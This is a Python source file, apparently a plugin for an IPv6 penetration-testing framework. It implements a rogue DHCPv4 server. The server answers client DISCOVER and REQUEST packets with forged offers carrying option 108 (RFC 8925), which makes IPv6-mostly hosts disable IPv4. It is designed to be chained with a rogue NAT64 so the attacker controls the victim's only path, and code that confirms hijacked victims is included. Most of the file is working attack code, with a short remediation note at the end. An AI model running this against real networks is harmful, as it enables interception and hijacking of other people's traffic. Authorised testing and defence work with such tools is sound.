"""Rogue DHCPv4 "IPv6-mostly" IPv4 suppression via DHCP option 108 (RFC 8925).

Root cause: RFC 8925 defines DHCPv4 option 108 ("IPv6-Only Preferred"), a 32-bit number of
seconds. An "IPv6-mostly" client that implements it and receives the option in a DHCPOFFER
or DHCPACK stops configuring IPv4 and disables its IPv4 stack for ``V6ONLY_WAIT`` seconds
(RFC 8925 Sec 3.4; default 1800). The option travels in the ordinary unauthenticated DHCPv4
exchange, so a rogue DHCPv4 server that answers a client's DISCOVER/REQUEST with option 108
and a large wait value makes a supporting victim give up IPv4 and fall back to the IPv6-only
path. Chained with a rogue NAT64/PREF64 (``nat64-pref64-rogue``) the attacker then owns the
victim's only remaining path - "drop IPv4, then own what's left". Clients that do not
implement option 108 MUST ignore it (RFC 8925 Sec 3.3), so the attack is naturally scoped to
IPv6-mostly hosts and harmless to the rest.

Reactive: the engine sniffs client->server DHCPv4 (UDP 67); we answer a DISCOVER with an
OFFER and a REQUEST with an ACK, both carrying option 108. ``synthetic_trigger`` lets a
dry-run preview the forged OFFER without listening.
"""
from __future__ import annotations

import ipaddress

from scapy.layers.dhcp import BOOTP, DHCP
from scapy.layers.inet import IP, UDP
from scapy.layers.l2 import Ether

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption

SERVER_PORT = 67
CLIENT_PORT = 68
OPT108 = "ipv6-only-preferred"   # scapy's name for DHCPv4 option 108 (RFC 8925)

# DHCP message-type names -> numeric code, so a trigger built in Python (string form) and one
# dissected off the wire (int form) are treated the same.
_MTYPE = {"discover": 1, "offer": 2, "request": 3, "decline": 4,
          "ack": 5, "nak": 6, "release": 7, "inform": 8}


class DHCPv4Opt108Suppress(AttackPlugin):
    id = "dhcpv4-opt108-suppress"
    name = "DHCPv4 option-108 IPv4 suppression (IPv6-mostly)"
    category = "dhcpv4"
    aliases = ("opt108-suppress", "ipv6-mostly-suppress", "v6only-preferred")
    description = (
        "Answer a client's DHCPv4 with option 108 (RFC 8925) and a large V6ONLY_WAIT so an "
        "IPv6-mostly victim disables IPv4 and falls back to the IPv6-only path - chain with "
        "a rogue NAT64/PREF64 to own the only remaining path."
    )
    survey_ref = "2.5"
    rfc_refs = ("RFC 8925", "RFC 8925 Sec 3.3", "RFC 8925 Sec 3.4", "RFC 7610")
    severity = "high"
    reactive = True
    dangerous = True
    requires_root = True
    efficacy = (
        "Only affects hosts that implement RFC 8925 'IPv6-mostly' (recent macOS/iOS, "
        "Android, Windows, some Linux) and request option 108; other hosts MUST ignore it. "
        "Impact is highest chained with a rogue NAT64/PREF64 that owns the IPv6-only path."
    )

    def __init__(self) -> None:
        super().__init__()
        # L2 addresses of clients we actually sent an option-108 reply to; verify()
        # only treats traffic from these hosts as evidence (kills false positives).
        self._offered_clients: set[str] = set()

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("v6only-wait",
                         "V6ONLY_WAIT seconds the victim disables IPv4 (RFC 8925 opt 108)",
                         default=1800, type=int),
            PluginOption("server-ip", "attacker's IPv4 server-id on the segment",
                         default="192.0.2.1"),
            PluginOption("offer", "IPv4 address to put in yiaddr (a supporting victim "
                                  "ignores it and disables IPv4 anyway)",
                         default="192.0.2.50"),
            PluginOption("lease-time", "DHCPv4 lease time in seconds", default=60, type=int),
            PluginOption("nat64-prefix",
                         "if chained with a rogue NAT64/PREF64, the prefix to watch so the "
                         "IPv6-only fallback is confirmed observably (e.g. 64:ff9b::/96)",
                         default=None),
        ]

    def sniff_filter(self, ctx: AttackContext) -> str:
        # Client -> server DHCPv4 (DISCOVER / REQUEST) arrive on UDP 67.
        return f"udp and dst port {SERVER_PORT}"

    # -------------------------------------------------- reactive reply construction
    @staticmethod
    def _dhcp_mtype(pkt) -> int | None:
        if not pkt.haslayer(DHCP):
            return None
        for opt in pkt[DHCP].options:
            if isinstance(opt, tuple) and opt[0] == "message-type":
                val = opt[1]
                if isinstance(val, str):
                    return _MTYPE.get(val)
                try:
                    return int(val)
                except (TypeError, ValueError):
                    return None
        return None

    def _reply_for(self, ctx: AttackContext, trigger):
        mtype = self._dhcp_mtype(trigger)
        # 1 = DISCOVER -> OFFER ; 3 = REQUEST -> ACK ; anything else is not ours.
        if mtype == 1:
            reply_mtype = "offer"
        elif mtype == 3:
            reply_mtype = "ack"
        else:
            return None

        xid = int(trigger[BOOTP].xid) if trigger.haslayer(BOOTP) else 0
        chaddr = trigger[BOOTP].chaddr if trigger.haslayer(BOOTP) else b""
        client_mac = trigger[Ether].src if trigger.haslayer(Ether) else "02:00:00:00:00:04"
        self._offered_clients.add(str(client_mac).lower())

        server_ip = str(ctx.opt("server-ip", "192.0.2.1"))
        yiaddr = str(ctx.opt("offer", "192.0.2.50"))
        wait = max(1, int(ctx.opt("v6only-wait", 1800)))
        lease = max(1, int(ctx.opt("lease-time", 60)))

        opts = [
            ("message-type", reply_mtype),
            ("server_id", server_ip),
            ("lease_time", lease),
            ("subnet_mask", "255.255.255.0"),
            (OPT108, wait),      # RFC 8925 option 108: disable IPv4 for `wait` seconds
            "end",
        ]
        bootp = BOOTP(op=2, xid=xid, yiaddr=yiaddr, siaddr=server_ip, chaddr=chaddr)
        return (Ether(src=ctx.src_mac, dst=client_mac)
                / IP(src=server_ip, dst="255.255.255.255")
                / UDP(sport=SERVER_PORT, dport=CLIENT_PORT)
                / bootp / DHCP(options=opts))

    def respond(self, ctx: AttackContext, trigger) -> list:
        if trigger is None:
            return []
        reply = self._reply_for(ctx, trigger)
        return [reply] if reply is not None else []

    def synthetic_trigger(self, ctx: AttackContext):
        """A representative IPv6-mostly client DISCOVER (option 108 in the request list) so a
        dry-run can preview the forged OFFER."""
        return (Ether(src="02:00:00:00:00:04", dst="ff:ff:ff:ff:ff:ff")
                / IP(src="0.0.0.0", dst="255.255.255.255")
                / UDP(sport=CLIENT_PORT, dport=SERVER_PORT)
                / BOOTP(op=1, xid=0x6C6C6C6C, chaddr=b"\x02\x00\x00\x00\x00\x04")
                / DHCP(options=[("message-type", "discover"),
                                ("param_req_list", [1, 3, 6, 108]), "end"]))

    # -------------------------------------------------- attacker-observable verification
    def verify_filter(self, ctx: AttackContext) -> str | None:
        """Victim fallback to the IPv6-only path.

        Chained with a rogue NAT64/PREF64 (``nat64-prefix`` set), the confirmable signal is
        the victim's traffic entering that prefix (observable). Standalone, the only signal is
        that the victim starts using unicast IPv6 after IPv4 was suppressed - indirect, so the
        finding is labelled ``inferred``.
        """
        prefix = ctx.opt("nat64-prefix")
        if prefix:
            try:
                net = ipaddress.ip_network(str(prefix), strict=False)
                return f"ip6 dst net {net.network_address}/{net.prefixlen}"
            except ValueError:
                return "ip6 and not multicast"
        return "ip6 and not multicast"

    def verify(self, ctx: AttackContext, observed: list) -> list[dict]:
        from scapy.layers.inet6 import IPv6

        prefix = ctx.opt("nat64-prefix")
        our = {str(ctx.src_ip)} if ctx.src_ip else set()
        net = None
        if prefix:
            try:
                net = ipaddress.ip_network(str(prefix), strict=False)
            except ValueError:
                net = None

        offered = {m.lower() for m in getattr(self, "_offered_clients", set())}
        into_prefix: list[tuple[str, str]] = []
        victims_by_mac: set[str] = set()   # IPv6 srcs whose L2 matches a host we offered to
        for pkt in observed:
            try:
                if not pkt.haslayer(IPv6):
                    continue
                src = str(pkt[IPv6].src)
                dst = str(pkt[IPv6].dst)
                if src in our:
                    continue
                if net is not None and ipaddress.ip_address(dst) in net:
                    into_prefix.append((src, dst))
                l2 = str(pkt[Ether].src).lower() if pkt.haslayer(Ether) else None
                if l2 is not None and l2 in offered:
                    victims_by_mac.add(src)
            except Exception:
                continue

        if net is not None and into_prefix:
            hosts = sorted({s for s, _ in into_prefix})
            sample = into_prefix[0]
            return [{
                "type": "opt108-ipv6only-hijack",
                "title": "Victim fell back to the rogue NAT64 after DHCPv4 option-108 suppressed IPv4",
                "severity": "high",
                "vantage": "observable",
                "rfc": "RFC 8925; RFC 6146",
                "detail": (
                    f"{len(hosts)} victim(s) ({', '.join(hosts)}) sent IPv6 traffic into the "
                    f"rogue NAT64 prefix {net} after option 108 (RFC 8925) made them disable "
                    "IPv4 - the attacker now owns the victim's only remaining path."
                ),
                "evidence": (
                    f"{len(into_prefix)} packet(s) into the rogue prefix; "
                    f"e.g. {sample[0]} -> {sample[1]}"
                ),
                "remediation": self.remediation(),
            }]

        if victims_by_mac and net is None:
            hosts = sorted(victims_by_mac)
            return [{
                "type": "opt108-ipv4-suppressed",
                "title": "Offered client shifted to IPv6-only after the option-108 offer (inferred)",
                "severity": "medium",
                "vantage": "inferred",
                "rfc": "RFC 8925 Sec 3.4",
                "detail": (
                    f"{len(hosts)} host(s) we sent the forged DHCPv4 option 108 to "
                    f"({', '.join(hosts)}) emitted unicast IPv6 during the window - consistent "
                    "with IPv4 being disabled (RFC 8925). Correlated to the offered client by "
                    "L2 address, but still indirect: set --nat64-prefix (chain a rogue "
                    "NAT64/PREF64) to confirm the hijack observably."
                ),
                "evidence": f"unicast IPv6 from offered client(s): {', '.join(hosts)}",
                "remediation": self.remediation(),
            }]
        return []

    def remediation(self) -> str:
        return (
            "Treat this as a rogue-DHCP problem: deploy DHCP snooping / 'DHCP guard' so "
            "client-facing access ports cannot source DHCPOFFER/ACK, plus 802.1X / port "
            "security. Option 108 (RFC 8925) is only honoured from the DHCP server the host "
            "accepts, so the same trusted-port controls that stop classic rogue DHCPv4 also "
            "stop option-108 abuse."
        )
